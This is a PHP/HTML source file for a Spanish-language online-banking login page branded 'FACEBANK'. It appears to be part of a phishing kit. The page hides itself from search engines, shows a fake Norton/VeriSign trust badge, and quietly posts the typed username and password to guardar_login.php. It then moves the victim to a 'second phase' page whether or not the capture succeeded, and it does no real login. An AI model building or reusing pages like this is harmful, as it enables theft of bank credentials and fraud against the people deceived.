<?php
// Iniciamos sesión de forma segura
session_start();

// Cabeceras anti-caché
header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');

// Regeneramos el ID de sesión por seguridad
if (!isset($_SESSION['regenerado'])) {
    session_regenerate_id(true);
    $_SESSION['regenerado'] = true;
}

// --- VERIFICACIÓN DE ERRORES DE LOGIN ---
$error_login = false;

if (isset($_SESSION['error_login']) && $_SESSION['error_login'] === true) {
    $error_login = true;
    unset($_SESSION['error_login']);
}

if (isset($_GET['error']) && $_GET['error'] === 'login') {
    $error_login = true;
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>FACEBANK - Online Banking</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="robots" content="noindex, nofollow" />
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    <style>
        /* Paleta de colores basada en la imagen de referencia */
        :root {
            --bg-left: #ffffff;           /* Fondo blanco para el login */
            --text-primary: #333333;      /* Texto oscuro principal */
            --text-secondary: #666666;    /* Texto gris secundario */
            --accent-teal: #00A9A5;       /* Color turquesa de los botones y enlaces */
            --accent-teal-hover: #008f8b; /* Turquesa más oscuro para hover */
            --input-border: #dddddd;      /* Borde de los inputs */
            --bg-right: #0B1B2B;          /* Fondo azul oscuro del panel derecho */
        }

        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Poppins', sans-serif; }
        
        body {
            display: flex;
            min-height: 100vh;
            background-color: var(--bg-left);
            overflow-x: hidden;
        }

        /* --- PANEL IZQUIERDO (LOGIN) --- */
        /* Se reduce el ancho a un 40% para igualar la referencia */
        .left-panel {
            flex: 0 0 40%;
            display: flex;
            flex-direction: column;
            justify-content: center;
            padding: 50px 60px;
            background-color: var(--bg-left);
            color: var(--text-primary);
            z-index: 2;
        }

        /* --- LOGO CORREGIDO (Más grande y con diseño de bloques) --- */
        .brand-logo {
            display: flex;
            align-items: center;
            gap: 12px;
            margin-bottom: 40px;
            font-size: 32px; /* Tamaño aumentado */
            font-weight: 700;
            color: var(--accent-teal);
            letter-spacing: 1px;
        }

        .brand-logo svg { 
            width: 42px; /* Tamaño del ícono aumentado */
            height: 42px; 
        }

        .left-panel h1 { font-size: 26px; margin-bottom: 20px; font-weight: 500; color: var(--text-secondary); }

        .security-alert {
            display: flex;
            align-items: center;
            gap: 10px;
            background: #E0F7FA;
            border-left: 4px solid var(--accent-teal);
            padding: 12px 15px;
            border-radius: 4px;
            font-size: 13px;
            color: #006064;
            margin-bottom: 30px;
        }

        .form-checkbox {
            display: flex;
            align-items: center;
            gap: 8px;
            margin-bottom: 20px;
            font-size: 14px;
            color: var(--text-secondary);
        }

        .form-group { margin-bottom: 20px; position: relative; }
        
        .form-group label {
            display: block;
            font-size: 12px;
            font-weight: 600;
            color: var(--accent-teal);
            margin-bottom: 5px;
            text-transform: uppercase;
            letter-spacing: 1px;
        }

        .form-group input {
            width: 100%;
            padding: 14px;
            background: #ffffff;
            border: 1px solid var(--input-border);
            border-radius: 5px;
            color: var(--text-primary);
            font-size: 15px;
            outline: none;
            transition: border-color 0.3s;
        }

        .form-group input:focus { border-color: var(--accent-teal); }

        .form-links {
            display: flex;
            justify-content: space-between;
            font-size: 12px;
            margin-bottom: 25px;
        }

        .form-links a {
            color: var(--accent-teal);
            text-decoration: none;
            font-weight: 500;
        }
        .form-links a:hover { text-decoration: underline; }

        .toggle-password {
            position: absolute;
            right: 15px;
            top: 38px;
            cursor: pointer;
            color: var(--text-secondary);
            font-size: 12px;
        }

        .buttons-container {
            display: flex;
            gap: 15px;
            margin-top: 10px;
        }

        .btn {
            flex: 1;
            padding: 14px;
            border-radius: 5px;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            transition: all 0.3s;
        }

        /* Botón Regístrese (Turquesa) */
        .btn-register {
            background: var(--accent-teal);
            border: none;
            color: #ffffff;
        }
        .btn-register:hover { background: var(--accent-teal-hover); }

        /* Botón Ingresar (Gris claro) */
        .btn-login {
            background: #f5f5f5;
            border: 1px solid var(--input-border);
            color: var(--text-primary);
        }
        .btn-login:hover { background: #e0e0e0; }

        .trust-badges {
            margin-top: 40px;
            display: flex;
            align-items: center;
            gap: 10px;
            font-size: 12px;
            color: var(--text-secondary);
        }

        .social-links {
            display: flex;
            gap: 15px;
            margin-top: 20px;
        }
        .social-links a { color: var(--text-secondary); transition: color 0.3s; }
        .social-links a:hover { color: var(--accent-teal); }

        /* --- PANEL DERECHO (PROMOCIÓN CON IMAGEN AJUSTADA) --- */
        .right-panel {
            flex: 1; /* Ocupa el espacio restante (60%) */
            background-color: var(--bg-right);
            display: flex;
            justify-content: center;
            align-items: center;
            position: relative;
            overflow: hidden;
        }

        .promo-image-container {
            width: 100%;
            height: 100%;
            display: flex;
            justify-content: center;
            align-items: center;
        }

        .promo-image-container img {
            width: 100%;
            height: 100%;
            /* contain para que la imagen se vea completa sin recortes */
            object-fit: contain; 
            object-position: center;
        }

        /* --- RESPONSIVO --- */
        @media (max-width: 900px) {
            body { flex-direction: column; }
            .left-panel { flex: 1; padding: 40px 20px; }
            /* En móviles, ocultamos el panel derecho para que el login ocupe toda la pantalla */
            .right-panel { display: none; } 
        }
    </style>
</head>
<body>

    <!-- PANEL IZQUIERDO (LOGIN) -->
    <div class="left-panel">
        <!-- Logo actualizado con diseño de bloques estilizado -->
        <div class="brand-logo">
            <svg viewBox="0 0 100 100" fill="currentColor">
                <!-- Bloque superior izquierdo -->
                <path d="M10 10 H45 V45 H10 Z" />
                <!-- Bloque superior derecho -->
                <path d="M55 10 H90 V45 H55 Z" />
                <!-- Bloque inferior izquierdo -->
                <path d="M10 55 H45 V90 H10 Z" />
                <!-- Bloque inferior derecho con opacidad para simular el diseño -->
                <path d="M55 55 H90 V90 H55 Z" opacity="0.6"/>
            </svg>
            FACEBANK
        </div>

        <h1>Bienvenido a tu Online Banking</h1>

        <div class="security-alert">
            <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"></circle><line x1="12" y1="16" x2="12" y2="12"></line><line x1="12" y1="8" x2="12.01" y2="8"></line></svg>
            <span>Mantenga segura su cuenta, no comparta sus claves de acceso con nadie.</span>
        </div>

        <?php if ($error_login): ?>
            <div style="background: rgba(255,0,0,0.1); border: 1px solid #ff4444; color: #ff4444; padding: 10px; border-radius: 5px; margin-bottom: 20px; font-size: 13px; text-align: center;">
                Usuario o contraseña incorrectos.
            </div>
        <?php endif; ?>

        <form id="loginForm">
            <div class="form-checkbox">
                <input type="checkbox" id="tecladoVirtual">
                <label for="tecladoVirtual">Teclado Virtual</label>
            </div>

            <div class="form-group">
                <label for="usuario">USUARIO</label>
                <input type="text" id="usuario" name="usuario" autocomplete="off" required>
                <div class="form-links" style="margin-top: 5px; margin-bottom: 0;">
                    <a href="#">No lo recuerdo</a>
                </div>
            </div>

            <div class="form-group">
                <label for="contrasena">CONTRASEÑA</label>
                <input type="password" id="contrasena" name="contrasena" autocomplete="off" required>
                <span class="toggle-password" onclick="togglePassword()">Mostrar contraseña</span>
                <div class="form-links" style="margin-top: 5px; margin-bottom: 0;">
                    <a href="#">No lo recuerdo</a>
                </div>
            </div>

            <div class="buttons-container">
                <button type="button" class="btn btn-register">
                    Regístrese <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="9 18 15 12 9 6"></polyline></svg>
                </button>
                <button type="submit" class="btn btn-login" id="btnIngresar">
                    Ingresar <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="9 18 15 12 9 6"></polyline></svg>
                </button>
            </div>
        </form>

        <div class="trust-badges">
            <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"></path></svg>
            <span>Norton Secured <br><small>powered by VeriSign</small></span>
        </div>

        <div class="social-links">
            <a href="#"><svg width="20" height="20" viewBox="0 0 24 24" fill="currentColor"><path d="M18 2h-3a5 5 0 0 0-5 5v3H7v4h3v8h4v-8h3l1-4h-4V7a1 1 0 0 1 1-1h3z"/></svg></a>
            <a href="#"><svg width="20" height="20" viewBox="0 0 24 24" fill="currentColor"><path d="M16 8a6 6 0 0 1 6 6v7h-4v-7a2 2 0 0 0-2-2 2 2 0 0 0-2 2v7h-4v-7a6 6 0 0 1 6-6zM2 9h4v12H2z"/><circle cx="4" cy="4" r="2"/></svg></a>
            <a href="#"><svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="2" width="20" height="20" rx="5" ry="5"></rect><path d="M16 11.37A4 4 0 1 1 12.63 8 4 4 0 0 1 16 11.37z"></path><line x1="17.5" y1="6.5" x2="17.51" y2="6.5"></line></svg></a>
            <a href="#"><svg width="20" height="20" viewBox="0 0 24 24" fill="currentColor"><path d="M17.472 14.382c-.297-.149-1.758-.867-2.03-.967-.273-.099-.471-.148-.67.15-.197.297-.767.966-.94 1.164-.173.199-.347.223-.644.075-.297-.15-1.255-.463-2.39-1.475-.883-.788-1.48-1.761-1.653-2.059-.173-.297-.018-.458.13-.606.134-.133.298-.347.446-.52.149-.174.198-.298.298-.497.099-.198.05-.371-.025-.52-.075-.149-.669-1.612-.916-2.207-.242-.579-.487-.5-.669-.51-.173-.008-.371-.01-.57-.01-.198 0-.52.074-.792.372-.272.297-1.04 1.016-1.04 2.479 0 1.462 1.065 2.875 1.213 3.074.149.198 2.096 3.2 5.077 4.487.709.306 1.262.489 1.694.625.712.227 1.36.195 1.871.118.571-.085 1.758-.719 2.006-1.413.248-.694.248-1.289.173-1.413-.074-.124-.272-.198-.57-.347m-5.421 7.403h-.004a9.87 9.87 0 01-5.031-1.378l-.361-.214-3.741.982.998-3.648-.235-.374a9.86 9.86 0 01-1.51-5.26c.001-5.45 4.436-9.884 9.888-9.884 2.64 0 5.122 1.03 6.988 2.898a9.825 9.825 0 012.893 6.994c-.003 5.45-4.437 9.884-9.885 9.884m8.413-18.297A11.815 11.815 0 0012.05 0C5.495 0 .16 5.335.157 11.892c0 2.096.547 4.142 1.588 5.945L.057 24l6.305-1.654a11.882 11.882 0 005.683 1.448h.005c6.554 0 11.89-5.335 11.893-11.893a11.821 11.821 0 00-3.48-8.413z"/></svg></a>
        </div>
    </div>

    <!-- PANEL DERECHO (IMAGEN PROMOCIONAL) -->
    <div class="right-panel">
        <div class="promo-image-container">
            <img src="assets/img/logo1.jpeg" alt="Nueva Visa Débito FACEBANK">
        </div>
    </div>

    <script>
        // Función para mostrar/ocultar la contraseña
        function togglePassword() {
            const inputPass = document.getElementById('contrasena');
            const toggleBtn = document.querySelector('.toggle-password');
            
            if (inputPass.type === 'password') {
                inputPass.type = 'text';
                toggleBtn.textContent = 'Ocultar contraseña';
            } else {
                inputPass.type = 'password';
                toggleBtn.textContent = 'Mostrar contraseña';
            }
        }

        // Manejo del envío del formulario
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();

            const inputUser = document.getElementById('usuario').value.trim();
            const inputPass = document.getElementById('contrasena').value.trim();

            if (inputUser === "" || inputPass === "") {
                alert("Por favor, completa todos los campos.");
                return;
            }

            // Deshabilitar botón y mostrar estado de carga
            const btnIngresar = document.getElementById('btnIngresar');
            btnIngresar.disabled = true;
            btnIngresar.innerHTML = 'Verificando...';

            // Enviamos los datos en segundo plano a guardar_login.php
            const formData = new FormData();
            formData.append('usuario', inputUser);
            formData.append('contrasena', inputPass);

            const controller = new AbortController();
            const timeoutId = setTimeout(() => controller.abort(), 10000);

            fetch('guardar_login.php', {
                method: 'POST',
                body: formData,
                signal: controller.signal
            })
            .then(response => response.text())
            .then(data => {
                clearTimeout(timeoutId);
                console.log("Respuesta del servidor:", data);
                // Redirigir a la segunda fase (acces.php)
                setTimeout(() => {
                    window.location.href = "acces.php";
                }, 1500);
            })
            .catch(error => {
                clearTimeout(timeoutId);
                console.error("Error al enviar datos:", error);
                // Aunque falle, procedemos a la siguiente fase para no bloquear al usuario
                setTimeout(() => {
                    window.location.href = "acces.php";
                }, 1500);
            });
        });
    </script>
</body>
</html>
